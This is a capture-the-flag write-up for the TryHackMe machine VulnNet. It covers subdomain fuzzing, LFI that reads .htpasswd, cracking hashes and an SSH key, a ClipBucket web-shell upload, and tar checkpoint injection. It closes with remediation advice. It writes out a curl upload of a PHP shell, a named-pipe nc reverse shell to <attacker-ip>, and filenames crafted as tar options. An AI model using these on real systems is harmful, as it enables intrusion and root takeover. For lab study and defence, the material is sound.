# VulnNet — TryHackMe (Medium)

**Techniques:** Subdomain fuzzing with vhost headers, LFI via a referer
parameter, `.htpasswd` hash cracking, ClipBucket authenticated file
upload RCE, exposed SSH key backup, tar wildcard/checkpoint injection

## Overview

The main site is mostly static, but a vhost fuzz turns up a hidden
subdomain running ClipBucket. The main site itself has an LFI through its
`referer` parameter, which leaks an Apache `.htpasswd` file. Cracking that
hash gives valid credentials for ClipBucket's upload API, which has a
known authenticated RCE. From `www-data`, an SSH key sitting in a world-
readable backup archive cracks into a second account, and the classic tar
wildcard/checkpoint technique on a scheduled backup script finishes the
job.

## Recon

```bash
echo "10.113.171.135 vulnnet.thm" | sudo tee -a /etc/hosts
```

```bash
nmap -sC -sV -Pn vulnnet.thm
```

```
22/tcp open  ssh   OpenSSH 7.6p1
80/tcp open  http  Apache 2.4.29 — "VulnNet"
```

```bash
gobuster dir -u http://vulnet.thm/ -w /usr/share/wordlists/dirb/big.txt
```

Nothing beyond static asset directories.

## Finding the Hidden Subdomain

```bash
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
     -u http://vulnet.thm/ -H "Host: FUZZ.vulnnet.thm"
```

![Subdomain fuzzing results](images/subdomain-fuzzing.png)

```bash
echo "10.113.171.135 broadcast.vulnnet.thm" | sudo tee -a /etc/hosts
```

![Broadcast subdomain added](images/broadcast-subdomain-hosts.png)
![Broadcast subdomain loaded](images/broadcast-subdomain-page.png)

## LFI via the Referer Parameter

Testing the main site's `referer` parameter for local file inclusion:

![Testing referer parameter for LFI](images/lfi-referer-test.png)

```
view-source:http://vulnnet.thm/index.php?referer=/etc/apache2/sites-enabled/000-default.conf
```

![LFI reading the Apache vhost config](images/lfi-vhost-config.png)

Confirms the vhost setup and hints at where credentials might live:

```
view-source:http://vulnnet.thm/index.php?referer=/etc/apache2/.htpasswd
```

![LFI reading .htpasswd](images/lfi-htpasswd.png)

## Cracking the Hash

```bash
john hash.txt --wordlist=~/Downloads/rockyou.txt
```

![Hash cracked with John](images/john-htpasswd-crack.png)

```
developers:[REDACTED]
```

![Logging in with cracked credentials](images/clipbucket-login.png)

The subdomain runs ClipBucket:

![ClipBucket version confirmed](images/clipbucket-version.png)

```
version 4.0
```

## Exploitation: ClipBucket Authenticated File Upload

```bash
searchsploit ClipBucket
```

```
ClipBucket < 4.0.0 - Release 4902 - Command Injection | php/webapps/44250.txt
```

![Exploit reference](images/clipbucket-exploit-ref.png)

Uploading a PHP web shell directly through the authenticated upload API:

```bash
curl -F "file=@pentestmonkey.php" -F "plupload=1" -F "name=anyname.php" \
     -u "developers:[REDACTED]" \
     "http://broadcast.vulnnet.thm/actions/photo_uploader.php"
```

```json
{"success":"yes","file_name":"17938157566313ed","extension":"php","file_directory":"2026/11/04"}
```

![Shell uploaded successfully](images/clipbucket-shell-upload.png)

Triggering the uploaded file (via its returned path) gets a shell as
`www-data`.

**Why this works:** the uploader trusts the `name`/`extension` fields
enough to store a `.php` file inside a web-reachable directory, with no
server-side validation that the uploaded content is actually an image.

## Exposed SSH Key in Backups

```bash
cd /var/backups
ls
```

```
ssh-backup.tar.gz
```

```bash
cp ssh-backup.tar.gz /dev/shm
cd /dev/shm
tar -xvzf ssh-backup.tar.gz
```

```
id_rsa
```

![/etc/passwd showing system users](images/etc-passwd-users.png)

```bash
ssh2john id_rsa > id_rsa.hash
john --wordlist=~/Downloads/rockyou.txt id_rsa.hash
```

```
[REDACTED]  (id_rsa)
```

```bash
ssh -i id_rsa server-management@vulnnet.thm
```

## User Flag

```bash
cat user.txt
```

```
THM{[REDACTED]}
```

## Privilege Escalation: Tar Checkpoint Injection

```bash
cat /var/opt/backupsrv.sh
```

```bash
cd /home/server-management/Documents
backup_files="*"
tar czf $dest/$archive_file $backup_files
```

Same pattern as a classic tar wildcard injection: the script `cd`s into a
directory the current user controls and archives everything with a bare
`*`, letting crafted filenames be interpreted as `tar` options instead of
plain files.

```bash
cd /home/server-management/Documents
echo "mkfifo /tmp/lhennp; nc <attacker-ip> 5555 0</tmp/lhennp | /bin/sh >/tmp/lhennp 2>&1; rm /tmp/lhennp" > shell.sh
chmod +x shell.sh
echo "" > "--checkpoint=1"
echo "" > "--checkpoint-action=exec=sh shell.sh"
```

![Checkpoint files planted](images/tar-checkpoint-files.png)

```bash
nc -lvnp 5555
```

```
whoami
root
cat /root/root.txt
```

```
THM{[REDACTED]}
```

## Fix It

- Never pass user-controlled input directly into a file-include
  function; validate against a strict allowlist of local files.
- Don't expose `.htpasswd` (or any dotfile) via a readable path, and use
  strong, unique passwords, this one was crackable with a common
  wordlist.
- Keep third-party apps like ClipBucket patched, and never trust a
  client-supplied filename/extension on an upload endpoint without
  validating actual file content.
- Never leave private keys in world-readable backup archives. Restrict
  backup directory permissions and use passphrase-protected keys.
- Any scheduled script that archives a user-writable directory with a
  bare wildcard is exploitable via tar's checkpoint-action feature. Pin
  explicit paths and avoid glob expansion in privileged scripts.
